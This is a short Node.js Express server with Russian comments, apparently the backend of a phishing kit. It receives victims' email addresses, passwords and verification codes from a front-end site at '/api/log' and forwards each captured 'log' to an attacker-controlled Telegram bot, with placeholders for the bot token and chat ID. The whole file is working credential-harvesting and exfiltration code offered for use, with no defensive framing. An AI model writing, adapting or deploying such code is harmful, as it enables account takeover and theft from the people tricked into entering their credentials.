const express = require('express');
const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static('public'));

// ВСТАВЬ СВОИ ДАННЫЕ СЮДА:
const TG_TOKEN = 'ТВОЙ_ТОКЕН_ОТ_BOTFATHER';
const TG_CHAT_ID = 'ТВОЙ_CHAT_ID';

// Функция отправки в Телеграм
async function sendToTelegram(data) {
    const text = `🚨 *Новый лог!*\n\n📧 Почта: \`${data.email || '-'}\`\n🔑 Пароль: \`${data.password || '-'}\`\n🔢 Код: \`${data.code || '-'}\`\n📌 Шаг: ${data.step || '-'}`;
    
    try {
        await fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TG_CHAT_ID,
                text: text,
                parse_mode: 'Markdown'
            })
        });
        console.log("✅ Лог отправлен в Телеграм");
    } catch (error) {
        console.error("❌ Ошибка отправки в Телеграм:", error);
    }
}

// Прием данных с сайта
app.post('/api/log', (req, res) => {
    console.log("🔥 Новый запрос:", req.body);
    sendToTelegram(req.body); // Вызываем отправку в ТГ
    res.json({ status: 'ok' });
});

// Простая страница для босса (на случай если он захочет зайти)
app.get('/admin', (req, res) => {
    res.send('<h1 style="font-family:sans-serif; text-align:center; margin-top:50px;">Все логи приходят в Telegram-бот! 😎</h1>');
});

app.listen(PORT, () => {
    console.log(`Сервер запущен на http://localhost:${PORT}`);
});
